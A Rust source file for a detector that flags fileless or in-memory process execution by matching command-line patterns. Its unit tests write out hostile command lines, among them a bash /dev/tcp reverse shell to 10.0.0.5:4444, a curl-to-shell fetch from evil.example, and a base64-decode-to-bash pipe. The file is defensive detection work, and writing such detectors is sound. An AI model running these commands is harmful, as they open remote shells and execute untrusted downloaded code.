//! Fileless / living-off-the-land execution detector: catches code that runs from memory, from
//! a pipe, or from an encoded blob instead of a file an on-disk scanner could see.
//!
//! Stateless and pure: it classifies a single process event by its command line and executable
//! path. These are the techniques a signature scan misses because nothing malicious is ever
//! written to disk.

use crate::event::{Finding, ProcessEvent, Severity};

/// Returns a finding if the process looks like fileless or in-memory execution.
pub fn inspect(ev: &ProcessEvent) -> Option<Finding> {
    let cmd = ev.cmdline.to_lowercase();
    let exe = ev.exe_path.to_lowercase();

    // Reverse/bind shell over bash's /dev/tcp|/dev/udp pseudo-device — classic fileless C2.
    if cmd.contains("/dev/tcp/") || cmd.contains("/dev/udp/") {
        return Some(Finding::new(
            Severity::Critical,
            "fileless reverse shell",
            format!("shell redirection to a network socket: {}", ev.cmdline),
        ));
    }

    // Executing from memory-backed storage: tmpfs /dev/shm or an anonymous memfd.
    if exe.starts_with("/dev/shm/")
        || exe.contains("memfd:")
        || cmd.contains("/dev/shm/")
        || cmd.contains("memfd:")
    {
        return Some(Finding::new(
            Severity::Critical,
            "execution from memory",
            format!("process image in memory-backed storage: {}", ev.exe_path),
        ));
    }

    let piped_to_shell = pipes_into_shell(&cmd);

    // Decode-and-execute: `... | base64 -d | sh`.
    if cmd.contains("base64") && (cmd.contains(" -d") || cmd.contains("--decode")) && piped_to_shell
    {
        return Some(Finding::new(
            Severity::Critical,
            "encoded payload piped to a shell",
            format!("base64-decoded content executed: {}", ev.cmdline),
        ));
    }

    // Download straight into a shell: `curl ... | sh`, `wget ... | bash`.
    if (cmd.contains("curl ") || cmd.contains("wget ")) && piped_to_shell {
        return Some(Finding::new(
            Severity::High,
            "remote script piped to a shell",
            format!("download executed without touching disk: {}", ev.cmdline),
        ));
    }

    // An interpreter running inline code that reaches for eval/exec/sockets.
    if inline_interpreter_payload(ev, &cmd) {
        return Some(Finding::new(
            Severity::High,
            "interpreter running inline code",
            format!("in-line script with exec/eval/socket: {}", ev.cmdline),
        ));
    }

    None
}

fn pipes_into_shell(cmd: &str) -> bool {
    [
        "| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| dash", "|dash",
    ]
    .iter()
    .any(|p| cmd.contains(p))
}

fn inline_interpreter_payload(ev: &ProcessEvent, cmd: &str) -> bool {
    let name = base(&ev.name);
    let is_interpreter = matches!(
        name.as_str(),
        "python" | "python3" | "perl" | "ruby" | "php" | "node" | "bash" | "sh"
    );
    let inline = cmd.contains(" -c ")
        || cmd.contains(" -e ")
        || cmd.contains(" -c'")
        || cmd.contains(" -e'");
    if !is_interpreter || !inline {
        return false;
    }
    cmd.contains("eval")
        || cmd.contains("exec(")
        || cmd.contains("base64")
        || cmd.contains("socket")
        || cmd.contains("os.system")
        || cmd.contains("subprocess")
}

fn base(name: &str) -> String {
    name.rsplit(['/', '\\'])
        .next()
        .unwrap_or(name)
        .to_lowercase()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn proc(name: &str, exe: &str, cmdline: &str) -> ProcessEvent {
        ProcessEvent {
            pid: 100,
            name: name.to_string(),
            parent: "bash".to_string(),
            exe_path: exe.to_string(),
            cmdline: cmdline.to_string(),
            euid: 1000,
            ruid: 1000,
        }
    }

    #[test]
    fn reverse_shell_is_critical() {
        let f = inspect(&proc(
            "bash",
            "/usr/bin/bash",
            "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
        ))
        .unwrap();
        assert_eq!(f.severity, Severity::Critical);
    }

    #[test]
    fn execution_from_dev_shm_is_critical() {
        let f = inspect(&proc("x", "/dev/shm/.hidden", "/dev/shm/.hidden")).unwrap();
        assert_eq!(f.severity, Severity::Critical);
    }

    #[test]
    fn base64_decode_pipe_is_critical() {
        let f = inspect(&proc(
            "bash",
            "/usr/bin/bash",
            "echo ZXZpbA== | base64 -d | bash",
        ))
        .unwrap();
        assert_eq!(f.severity, Severity::Critical);
    }

    #[test]
    fn curl_pipe_to_shell_is_high() {
        let f = inspect(&proc(
            "bash",
            "/usr/bin/bash",
            "curl -s http://evil.example/x.sh | sh",
        ))
        .unwrap();
        assert_eq!(f.severity, Severity::High);
    }

    #[test]
    fn inline_python_socket_is_high() {
        let f = inspect(&proc(
            "python3",
            "/usr/bin/python3",
            "python3 -c 'import socket,subprocess,os'",
        ))
        .unwrap();
        assert_eq!(f.severity, Severity::High);
    }

    #[test]
    fn ordinary_commands_are_ignored() {
        assert!(inspect(&proc("bash", "/usr/bin/bash", "bash -lc ls").to_owned()).is_none());
        assert!(inspect(&proc("python3", "/usr/bin/python3", "python3 app.py")).is_none());
        assert!(inspect(&proc("cat", "/usr/bin/cat", "cat /etc/hostname")).is_none());
    }
}
